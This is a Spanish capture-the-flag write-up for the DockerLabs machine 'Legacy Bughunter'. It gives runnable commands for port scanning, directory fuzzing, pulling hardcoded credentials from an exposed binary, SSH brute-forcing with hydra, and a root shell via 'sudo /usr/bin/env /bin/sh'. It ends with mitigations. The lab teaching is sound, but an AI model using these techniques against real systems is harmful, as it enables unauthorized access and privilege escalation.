# 🕹️ Writeup — Legacy Bughunter (DockerLabs)

Writeup de la máquina **Legacy Bughunter** de [DockerLabs](https://dockerlabs.es/), un laboratorio
de hacking ético inspirado en el universo **Tron**. Para resolverla combinamos reconocimiento,
fuzzing de directorios, análisis estático de un binario, un poco de ingeniería social, fuerza bruta
por SSH y escalada de privilegios abusando de `sudo`.

> **Nota de autoría:** la máquina ha sido resuelta por el autor del repositorio a partir de sus
> propios comandos, pruebas y capturas. El documento se ha redactado y maquetado con ayuda de IA
> usando únicamente esas salidas reales; no se han inventado resultados.

---

## 📑 Ficha técnica

| Campo                 | Valor                                             |
|-----------------------|---------------------------------------------------|
| **Máquina**           | Legacy Bughunter                                  |
| **Plataforma**        | DockerLabs (`https://dockerlabs.es/maquinas/363/`)|
| **Dificultad**        | Fácil                                             |
| **Estado**            | Completada                                        |
| **Entorno**           | WSL Debian (trixie) con herramientas de pentest   |
| **IP objetivo**       | `172.17.0.2`                                       |
| **Vector principal**  | Archivo expuesto en la web + fuerza bruta SSH     |
| **Acceso root**       | Abuso de `sudo /usr/bin/env` (GTFOBins)           |

**Resumen del reto:** la web deja a la vista un binario (`/legacy`) compilado en COBOL con una flag
y credenciales incrustadas. Un ataque de diccionario temático sobre SSH da acceso al sistema, y una
regla de `sudo` mal configurada permite convertirse en `root`.

---

## 🗂️ Índice

- [1. Preparación del entorno](#1-preparación-del-entorno)
- [2. Reconocimiento](#2-reconocimiento)
- [3. Análisis de la web y la imagen (esteganografía)](#3-análisis-de-la-web-y-la-imagen-esteganografía)
- [4. Fuzzing de directorios](#4-fuzzing-de-directorios)
- [5. Análisis del binario y la flag](#5-análisis-del-binario-y-la-flag)
- [6. Acceso por SSH (fuerza bruta)](#6-acceso-por-ssh-fuerza-bruta)
- [7. Escalada de privilegios a root](#7-escalada-de-privilegios-a-root)
- [8. Conclusiones y mitigaciones](#8-conclusiones-y-mitigaciones)

---

## 1. Preparación del entorno

Copiamos el `.zip` de la máquina a nuestra carpeta de trabajo y lo descomprimimos.

```bash
# Copiamos el .zip descargado a la carpeta de la máquina
sudo cp /mnt/c/Users/Administrador/Downloads/legacybughunter.zip ~/HackEtiLabs/docker/legacybughunter/
cd ~/HackEtiLabs/docker/legacybughunter/
ls
```

*Figura 1: copiamos el `.zip` de la máquina a la carpeta de trabajo.*

![Copiar zip](images/01-preparacion-copiar-zip.png)

```bash
# Descomprimimos el contenido
sudo unzip legacybughunter.zip
```

*Figura 2: descompresión del `.zip` (incluye el script de despliegue y el `.tar`).*

![Unzip](images/02-preparacion-unzip.png)

```bash
# Desplegamos la máquina vulnerable en Docker
sudo bash auto_deploy.sh legacybughunter.tar
```

*Figura 3: el script levanta el contenedor y nos deja la máquina en `172.17.0.2`.*

![Despliegue](images/03-preparacion-deploy.png)

---

## 2. Reconocimiento

Primero comprobamos que la máquina responde.

```bash
ping -c 4 172.17.0.2
# -c 4   Envía solo 4 paquetes y para
```

El `ttl=64` nos confirma que es un host Linux en nuestra propia red/Docker (64 es el valor por
defecto en Linux), y los tiempos de ~0.1 ms indican que la comunicación es prácticamente instantánea.

*Figura 4: la máquina responde al ping; `ttl=64` → Linux local.*

![Ping](images/04-reconocimiento-ping.png)

Enumeramos **todos** los puertos y los servicios que corren detrás.

```bash
nmap -sC -sV -Pn -n -T4 -p- --open 172.17.0.2
# -sC        Lanza los scripts de reconocimiento por defecto de nmap
# -sV        Detecta la versión de cada servicio
# -Pn        No hace ping previo (ya sabemos que está viva)
# -n         No resuelve DNS (más rápido)
# -T4        Timing agresivo pero rápido (vale en laboratorio local)
# -p-        Escanea los 65535 puertos
# --open     Muestra solo los puertos abiertos
```

Encontramos dos servicios:

| Puerto | Servicio | Versión                        |
|--------|----------|--------------------------------|
| 22/tcp | SSH      | OpenSSH 8.9p1 (Ubuntu)         |
| 80/tcp | HTTP     | Apache httpd 2.4.52 (Ubuntu)   |

*Figura 5: nmap revela SSH (22) y Apache (80).*

![Nmap](images/05-reconocimiento-nmap.png)

---

## 3. Análisis de la web y la imagen (esteganografía)

La web (temática Tron) muestra un mensaje llamativo:

> *todos los archivos estan ocultos hacker ninguno sistema es seguro*
> *(las faltas son originales del mensaje)*

Eso nos hace sospechar de comentarios ocultos, ficheros escondidos o **esteganografía** en la
imagen de fondo. Nos descargamos la imagen porque pesa demasiado (1,3 MB) para ser solo un fondo.

```bash
# Descargamos la imagen de fondo
sudo wget http://172.17.0.2/legacy.png
```

*Figura 6: descarga de `legacy.png` (1,3 MB, sospechosamente grande).*

![Descarga imagen](images/06-web-descarga-imagen.png)

Revisamos los metadatos. Nos llama la atención un `Raw Profile Type App11` de **12329 bytes**, cuando
un perfil normal ocupa ~3 KB. Ese campo es un vector clásico de esteganografía.

```bash
# Vemos los metadatos de la imagen
exiftool legacy.png

# Extraemos el perfil sospechoso a un archivo
exiftool -b -RawProfileTypeApp11 legacy.png > app11.bin
file app11.bin        # -> ASCII text

# Steghide no soporta PNG, probamos con zsteg
zsteg -a legacy.png
```

**Resultado: falso positivo.** Ese bloque App11 es un manifiesto **C2PA/SynthID de Google**
(metadatos de imagen generada por IA), no un mensaje oculto. Descartamos la imagen y seguimos por
otro camino.

*Figura 7 y 8: metadatos con el perfil App11 anómalo que resulta ser una marca de IA.*

![Exiftool 1](images/07-estegano-exiftool-1.png)

![Exiftool 2](images/08-estegano-exiftool-2.png)

---

## 4. Fuzzing de directorios

Buscamos archivos y rutas ocultas en el servidor web con **gobuster**.

```bash
gobuster dir -u http://172.17.0.2 -w common.txt
# dir           Modo de enumeración de directorios
# -u            URL objetivo
# -w            Diccionario de rutas a probar
```

> **Nota — diccionario:** en Debian no existe el paquete `seclists`. Si no tienes el `common.txt`,
> lo más rápido es bajar solo ese archivo:
> ```bash
> wget https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt
> ```

Entre los resultados aparece un archivo sin extensión llamado **`legacy`** (Status 200). Los
`.hta*` y `server-status` salen con 403 (prohibidos) y no sirven.

*Figura 9 y 10: gobuster descubre `/legacy` (200, 78192 bytes).*

![Gobuster 1](images/09-gobuster-1.png)

![Gobuster legacy](images/10-gobuster-legacy.png)

---

## 5. Análisis del binario y la flag

Leemos el contenido del archivo directamente con una tubería, sin guardarlo en disco (así evitamos
problemas de permisos en la carpeta).

```bash
# Mostramos las cadenas de texto del binario
curl -s http://172.17.0.2/legacy | strings | head -40
```

Entre las cadenas vemos llamadas a `libcob.so.4`, `cob_display`, `cob_accept`, `cob_cmp`... → es un
ejecutable **compilado de COBOL** (GnuCOBOL). Justo antes de los mensajes de validación aparece la
palabra `hacker` (usuario/contraseña esperados) y, al "acertar", imprime la flag.

*Figura 11 y 12: análisis estático con `strings`; aparecen las credenciales y la flag.*

![Strings 1](images/11-strings-1.png)

![Strings flag](images/12-strings-flag.png)

Filtramos directamente la flag:

```bash
curl -s http://172.17.0.2/legacy | strings | grep -i "DL{"
```

> 🚩 **Flag:** `DL{ningun sistema es seguro}`

*Figura 13: extracción directa de la flag.*

![Flag grep](images/13-flag-grep.png)

Confirmamos el tipo de archivo:

```bash
curl -s http://172.17.0.2/legacy | file -
# -> ELF 64-bit LSB pie executable, x86-64 ... not stripped
```

*Figura 14: el archivo es un ELF de 64 bits (binario COBOL).*

![File ELF](images/14-file-elf.png)

> **Vulnerabilidad 1 — CWE-798: credenciales codificadas en duro.** La contraseña está incrustada
> en el propio binario, que además es descargable desde la web (CWE-538: información sensible en
> archivo accesible).

---

## 6. Acceso por SSH (fuerza bruta)

La combinación `hacker/hacker` del binario no funciona en SSH, así que montamos un diccionario con
palabras del universo **Tron** (ingeniería social basada en la temática de la máquina).

```bash
# Creamos el diccionario temático
cat << 'EOF' > tron.txt
hacker
legacy
flynn
sam
quorra
clu
grid
tron
rinzler
zuse
castor
jarvis
iso
creator
user
program
sark
mcp
alan
bradley
dillinger
encom
disco
EOF
```

```bash
# Fuerza bruta usando la misma lista como usuarios y contraseñas
hydra -L tron.txt -P tron.txt ssh://172.17.0.2 -t 4
# -L   Lista de usuarios
# -P   Lista de contraseñas
# -t 4 4 hilos en paralelo
```

Obtenemos **dos** credenciales válidas: `legacy:legacy` y `flynn:flynn`.

```bash
# Nos conectamos con el usuario encontrado (contraseña: legacy)
ssh legacy@172.17.0.2
```

*Figura 15: hydra encuentra las credenciales y entramos por SSH.*

![SSH hydra](images/15-ssh-hydra.png)

> **Vulnerabilidad 2 — CWE-307/521: autenticación SSH débil.** Contraseñas predecibles y sin
> límite de intentos permiten el acceso por diccionario.

---

## 7. Escalada de privilegios a root

Ya dentro, revisamos el directorio y, sobre todo, qué podemos ejecutar como administrador.

```bash
ls -la
sudo -l
```

El resultado de `sudo -l` nos dice que el usuario puede ejecutar `/usr/bin/env` como `root`
**sin contraseña** (`NOPASSWD`). Ese binario está documentado en [GTFOBins](https://gtfobins.github.io/gtfobins/env/)
como vía de escape a una shell privilegiada.

```bash
# Abusamos de env para lanzar una shell como root
sudo /usr/bin/env /bin/sh
id
# -> uid=0(root) gid=0(root) groups=0(root)
```

¡Somos **root**!

*Figura 16: `sudo -l` muestra el permiso sobre `env` y escalamos a root.*

![Privesc root](images/16-privesc-root.png)

Comprobamos si hay una segunda flag en el sistema:

```bash
find / -iname "*flag*" -o -iname "*root.txt*" 2>/dev/null
```

No hay más flags: la única es la que ya encontramos en la web.

> **Vulnerabilidad 3 — CWE-250/269: `sudo` mal configurado.** Conceder `NOPASSWD` sobre un binario
> capaz de invocar subprocesos (`env`) permite la escalada directa a root.

---

## 8. Conclusiones y mitigaciones

**Recorrido de la intrusión:**

1. Reconocimiento → SSH (22) y web (80) abiertos.
2. La pista de la imagen era un **falso positivo** (marca de IA de Google).
3. Fuzzing → archivo `/legacy` oculto con la **flag** y credenciales incrustadas.
4. Fuerza bruta SSH con diccionario temático → acceso como `legacy`.
5. Abuso de `sudo /usr/bin/env` → **root**.

**Vulnerabilidades y mitigaciones:**

- **Archivo sensible accesible (CWE-538):** deshabilitar el listado de directorios en Apache
  (`Options -Indexes`) y no dejar binarios ni backups en `/var/www/html`.
- **Credenciales en duro (CWE-798):** nunca guardar contraseñas en el código; usar variables de
  entorno o gestores de secretos (Vault, AWS Secrets Manager).
- **Autenticación SSH débil (CWE-307/521):** usar autenticación por clave pública
  (`PasswordAuthentication no`), `MaxAuthTries 3`, Fail2Ban y políticas de contraseñas robustas.
- **`sudo` mal configurado (CWE-250/269):** auditar `/etc/sudoers` con `visudo`, aplicar el
  principio de mínimo privilegio y evitar `NOPASSWD` sobre binarios que lanzan subprocesos.

---

*Writeup con fines educativos. Todas las pruebas se han realizado sobre una máquina de laboratorio
propia y aislada (DockerLabs). "Ningún sistema es seguro" 🕹️*
